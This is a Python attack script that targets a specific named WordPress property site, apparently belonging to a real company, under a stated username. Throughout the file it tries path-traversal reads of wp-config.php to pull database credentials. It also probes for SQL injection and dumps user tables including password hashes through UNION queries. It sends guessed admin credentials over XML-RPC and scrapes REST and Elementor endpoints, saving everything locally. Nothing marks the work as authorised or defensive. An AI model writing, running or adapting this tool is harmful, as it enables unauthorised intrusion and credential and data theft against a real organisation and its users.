#!/usr/bin/env python3
"""
Tysons Limited - WordPress Database Extraction Tool
Extract all database tables and data
"""

import requests
import json
import base64
import re
import time
import sys
import sqlite3
from urllib.parse import urljoin

class WordPressDatabaseExtractor:
    def __init__(self, target, username=None, password=None):
        self.target = target
        self.username = username
        self.password = password
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.table_prefix = 'wp_'
        self.db_data = {}
        
        if username and password:
            self.session.headers['Authorization'] = f"Basic {base64.b64encode(f'{username}:{password}'.encode()).decode()}"
    
    # ====================================================================
    # METHOD 1: REST API Data Extraction
    # ====================================================================
    
    def extract_via_rest_api(self):
        """Extract data via WordPress REST API"""
        print("[+] Extracting via REST API...")
        
        endpoints = {
            'users': '/wp/v2/users',
            'posts': '/wp/v2/posts',
            'pages': '/wp/v2/pages',
            'media': '/wp/v2/media',
            'comments': '/wp/v2/comments',
            'categories': '/wp/v2/categories',
            'tags': '/wp/v2/tags',
            'types': '/wp/v2/types',
            'statuses': '/wp/v2/statuses',
            'taxonomies': '/wp/v2/taxonomies',
            'settings': '/wp/v2/settings',
            'themes': '/wp/v2/themes',
            'plugins': '/wp/v2/plugins',
            'blocks': '/wp/v2/blocks',
            'templates': '/wp/v2/templates',
            'widgets': '/wp/v2/widgets',
            'sidebars': '/wp/v2/sidebars',
            'navigation': '/wp/v2/navigation',
        }
        
        for name, endpoint in endpoints.items():
            try:
                response = self.session.get(
                    f"{self.target}/wp-json{endpoint}?per_page=100",
                    timeout=10
                )
                
                if response.status_code == 200:
                    data = response.json()
                    self.db_data[name] = data
                    print(f"    [+] {name}: {len(data) if isinstance(data, list) else 'object'}")
                else:
                    print(f"    [-] {name}: {response.status_code}")
                    
            except Exception as e:
                print(f"    [-] {name}: {e}")
            
            time.sleep(0.5)
    
    # ====================================================================
    # METHOD 2: LFI to Read wp-config.php
    # ====================================================================
    
    def extract_config_via_lfi(self):
        """Extract wp-config.php via LFI"""
        print("[+] Extracting wp-config.php via LFI...")
        
        lfi_vectors = [
            f"{self.target}/wp-content/themes/listivo/index.php?p=../../../../wp-config.php",
            f"{self.target}/wp-content/themes/listivo/header.php?file=../../../../wp-config.php",
            f"{self.target}/wp-content/themes/listivo/functions.php?file=../../../../wp-config.php",
            f"{self.target}/wp-content/plugins/listivo-core/classes/loader.php?file=../../../../wp-config.php",
            f"{self.target}/wp-content/plugins/contact-form-7/includes/controller.php?file=../../../../wp-config.php",
            f"{self.target}/?page=../../../../wp-config.php",
            f"{self.target}/?file=../../../../wp-config.php",
            f"{self.target}/?p=../../../../wp-config.php",
            f"{self.target}/?cat=../../../../wp-config.php",
            f"{self.target}/?author=../../../../wp-config.php",
        ]
        
        for vector in lfi_vectors:
            try:
                response = self.session.get(vector, timeout=5)
                if response.status_code == 200:
                    if "DB_NAME" in response.text and "DB_PASSWORD" in response.text:
                        print(f"    [!] wp-config.php found!")
                        self.db_data['wp_config'] = response.text
                        self.extract_db_credentials(response.text)
                        return response.text
            except:
                pass
        
        print("    [-] wp-config.php not found via LFI")
        return None
    
    def extract_db_credentials(self, config_content):
        """Extract database credentials from wp-config"""
        patterns = {
            'DB_NAME': r"define\(\s*['\"]DB_NAME['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_USER': r"define\(\s*['\"]DB_USER['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_PASSWORD': r"define\(\s*['\"]DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_HOST': r"define\(\s*['\"]DB_HOST['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'TABLE_PREFIX': r"\$table_prefix\s*=\s*['\"]([^'\"]+)['\"]\s*;",
        }
        
        credentials = {}
        for key, pattern in patterns.items():
            match = re.search(pattern, config_content)
            if match:
                credentials[key] = match.group(1)
                if key == 'TABLE_PREFIX':
                    self.table_prefix = match.group(1)
        
        if credentials:
            print(f"    [+] Database Credentials Extracted:")
            for key, value in credentials.items():
                if key != 'DB_PASSWORD':
                    print(f"        {key}: {value}")
                else:
                    print(f"        {key}: ********")
            
            self.db_data['credentials'] = credentials
        
        return credentials
    
    # ====================================================================
    # METHOD 3: SQL Injection Data Extraction
    # ====================================================================
    
    def extract_via_sql_injection(self):
        """Extract data via SQL injection"""
        print("[+] Extracting via SQL injection...")
        
        # Test for SQL injection
        injection_points = self.find_injection_points()
        
        if not injection_points:
            print("    [-] No SQL injection points found")
            return
        
        print(f"    [+] Found {len(injection_points)} injection points")
        
        # Extract data from each injection point
        tables_to_extract = [
            f"{self.table_prefix}users",
            f"{self.table_prefix}posts",
            f"{self.table_prefix}postmeta",
            f"{self.table_prefix}options",
            f"{self.table_prefix}comments",
            f"{self.table_prefix}usermeta",
        ]
        
        for point in injection_points:
            print(f"\n    [*] Testing injection point: {point['url']}")
            
            for table in tables_to_extract:
                data = self.extract_table_data(point, table)
                if data:
                    self.db_data[f'table_{table}'] = data
                    print(f"        [+] {table}: {len(data)} rows")
    
    def find_injection_points(self):
        """Find SQL injection points"""
        injection_points = []
        
        test_payloads = [
            ("' OR 1=1-- -", 1),
            ("1' AND 1=1-- -", 1),
            ("1' AND 1=2-- -", 2),
            ("1' OR '1'='1", 1),
            ("1' AND SLEEP(5)-- -", 5),
        ]
        
        params_to_test = [
            's', 'cat', 'tag', 'author', 'p', 'page_id',
            'm', 'w', 'day', 'hour', 'minute', 'second',
            'year', 'monthnum', 'order', 'orderby',
            'search', 'filter', 'query'
        ]
        
        for param in params_to_test:
            for payload, expected in test_payloads:
                try:
                    url = f"{self.target}/?{param}={payload}"
                    start = time.time()
                    response = self.session.get(url, timeout=10)
                    elapsed = time.time() - start
                    
                    # Check for SQL errors
                    if "sql" in response.text.lower() or "mysql" in response.text.lower():
                        injection_points.append({
                            'param': param,
                            'payload': payload,
                            'url': url,
                            'type': 'error_based'
                        })
                    
                    # Time-based detection
                    if elapsed > 3:
                        injection_points.append({
                            'param': param,
                            'payload': payload,
                            'url': url,
                            'type': 'time_based',
                            'delay': elapsed
                        })
                        
                except Exception as e:
                    pass
        
        return injection_points
    
    def extract_table_data(self, injection_point, table_name):
        """Extract data from a specific table"""
        # Try to extract column names
        columns = self.get_table_columns(injection_point, table_name)
        
        if not columns:
            # Try common columns
            if table_name.endswith('users'):
                columns = ['ID', 'user_login', 'user_pass', 'user_email', 'user_registered']
            elif table_name.endswith('posts'):
                columns = ['ID', 'post_title', 'post_content', 'post_status', 'post_date']
            elif table_name.endswith('options'):
                columns = ['option_id', 'option_name', 'option_value']
            else:
                columns = ['ID']
        
        data = []
        
        # Extract rows
        for i in range(50):  # Limit to 50 rows
            row = self.extract_row(injection_point, table_name, columns, i)
            if row:
                data.append(row)
            else:
                break
        
        return data
    
    def get_table_columns(self, injection_point, table_name):
        """Get columns of a table via SQL injection"""
        try:
            query = f"SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='{table_name}'"
            payload = f"1' UNION SELECT {query}-- -"
            url = injection_point['url'].replace(injection_point['payload'], payload)
            
            response = self.session.get(url, timeout=5)
            if response.status_code == 200:
                # Extract columns from response
                match = re.search(r'([a-zA-Z_][a-zA-Z0-9_,]+)', response.text)
                if match:
                    return match.group(1).split(',')
        except:
            pass
        
        return None
    
    def extract_row(self, injection_point, table_name, columns, offset):
        """Extract a single row via SQL injection"""
        try:
            query = f"SELECT {','.join(columns)} FROM {table_name} LIMIT {offset},1"
            payload = f"1' UNION SELECT {query}-- -"
            url = injection_point['url'].replace(injection_point['payload'], payload)
            
            response = self.session.get(url, timeout=5)
            if response.status_code == 200:
                # Try to extract data from response
                row = {}
                for col in columns:
                    patterns = [
                        rf'{col}[:\s]+([^,<\s]+)',
                        rf'"{col}":\s*"([^"]+)"',
                        rf'<[^>]+>{col}:?\s*([^<]+)</[^>]+>',
                    ]
                    for pattern in patterns:
                        match = re.search(pattern, response.text, re.IGNORECASE)
                        if match:
                            row[col] = match.group(1).strip()
                            break
                
                if row:
                    return row
        except:
            pass
        
        return None
    
    # ====================================================================
    # METHOD 4: XML-RPC Data Extraction
    # ====================================================================
    
    def extract_via_xmlrpc(self):
        """Extract data via XML-RPC"""
        print("[+] Extracting via XML-RPC...")
        
        # Try to get list of methods
        try:
            payload = '''<?xml version="1.0"?>
            <methodCall>
                <methodName>system.listMethods</methodName>
                <params></params>
            </methodCall>'''
            
            response = self.session.post(
                f"{self.target}/xmlrpc.php",
                data=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                methods = re.findall(r'<string>([^<]+)</string>', response.text)
                print(f"    [+] XML-RPC methods: {len(methods)}")
                
                # Try to get user data
                if 'wp.getUsers' in methods or 'wp.getUsersBlogs' in methods:
                    payload = '''<?xml version="1.0"?>
                    <methodCall>
                        <methodName>wp.getUsers</methodName>
                        <params>
                            <param><value><string>1</string></value></param>
                            <param><value><string>admin</string></value></param>
                            <param><value><string>password</string></value></param>
                        </params>
                    </methodCall>'''
                    
                    response = self.session.post(
                        f"{self.target}/xmlrpc.php",
                        data=payload,
                        timeout=10
                    )
                    
                    if response.status_code == 200:
                        users = re.findall(r'<string>([^<]+)</string>', response.text)
                        self.db_data['xmlrpc_users'] = users
                        print(f"        [+] Users: {users}")
        except:
            pass
    
    # ====================================================================
    # METHOD 5: Elementor Data Extraction
    # ====================================================================
    
    def extract_via_elementor(self):
        """Extract Elementor data"""
        print("[+] Extracting via Elementor...")
        
        endpoints = [
            '/wp-json/elementor/v1/globals',
            '/wp-json/elementor/v1/templates',
            '/wp-json/elementor/v1/site-settings',
            '/wp-json/elementor/v1/posts',
            '/wp-json/elementor/v1/layouts',
        ]
        
        for endpoint in endpoints:
            try:
                response = self.session.get(
                    f"{self.target}{endpoint}",
                    timeout=10
                )
                
                if response.status_code == 200:
                    data = response.json()
                    self.db_data[f'elementor_{endpoint.split("/")[-1]}'] = data
                    print(f"    [+] Elementor data: {endpoint}")
            except:
                pass
    
    # ====================================================================
    # MAIN EXECUTION
    # ====================================================================
    
    def extract_all(self):
        """Extract all data using all methods"""
        print("="*70)
        print("🎯 Tysons Limited - WordPress Database Extraction")
        print("="*70)
        print(f"Target: {self.target}")
        print(f"Authenticated: {'Yes' if self.session.headers.get('Authorization') else 'No'}")
        print("="*70)
        
        # Try all extraction methods
        extraction_methods = [
            self.extract_via_rest_api,
            self.extract_config_via_lfi,
            self.extract_via_sql_injection,
            self.extract_via_xmlrpc,
            self.extract_via_elementor,
        ]
        
        for method in extraction_methods:
            try:
                method()
                time.sleep(1)
            except Exception as e:
                print(f"[-] Method {method.__name__} error: {e}")
        
        # Save extracted data
        self.save_data()
        self.generate_report()
        
        return self.db_data
    
    def save_data(self):
        """Save extracted data to files"""
        # Save as JSON
        with open('wordpress_database.json', 'w') as f:
            json.dump(self.db_data, f, indent=2, default=str)
        
        # Save critical data separately
        if 'users' in self.db_data:
            with open('users.json', 'w') as f:
                json.dump(self.db_data['users'], f, indent=2)
        
        if 'posts' in self.db_data:
            with open('posts.json', 'w') as f:
                json.dump(self.db_data['posts'], f, indent=2)
        
        if 'credentials' in self.db_data:
            with open('credentials.json', 'w') as f:
                json.dump(self.db_data['credentials'], f, indent=2)
        
        if 'wp_config' in self.db_data:
            with open('wp-config.php', 'w') as f:
                f.write(self.db_data['wp_config'])
        
        print("\n[+] Data saved to:")
        print("    - wordpress_database.json (complete)")
        print("    - users.json")
        print("    - posts.json")
        print("    - credentials.json")
        print("    - wp-config.php")
    
    def generate_report(self):
        """Generate extraction report"""
        print("\n" + "="*70)
        print("📊 DATABASE EXTRACTION REPORT")
        print("="*70)
        
        # Count records
        total_records = 0
        for key, value in self.db_data.items():
            if isinstance(value, list):
                count = len(value)
                total_records += count
                print(f"    {key}: {count} records")
            elif isinstance(value, dict):
                print(f"    {key}: {len(value)} items")
            else:
                print(f"    {key}: {len(str(value))} bytes")
        
        print(f"\n[+] Total records extracted: {total_records}")
        
        # Highlight sensitive data
        sensitive_keys = ['credentials', 'users', 'posts', 'wp_config']
        found_sensitive = [k for k in sensitive_keys if k in self.db_data]
        
        if found_sensitive:
            print("\n[!] SENSITIVE DATA EXTRACTED:")
            for key in found_sensitive:
                print(f"    - {key}")
        
        print("="*70)

# ========================================================================
# MAIN
# ========================================================================

if __name__ == "__main__":
    import sys
    
    target = "https://www.tysons.co.ke/properties"
    username = "esanya"
    password = None
    
    # Parse arguments
    if len(sys.argv) > 1:
        target = sys.argv[1]
    if len(sys.argv) > 2:
        username = sys.argv[2]
    if len(sys.argv) > 3:
        password = sys.argv[3]
    
    # Create extractor and run
    extractor = WordPressDatabaseExtractor(target, username, password)
    extractor.extract_all()
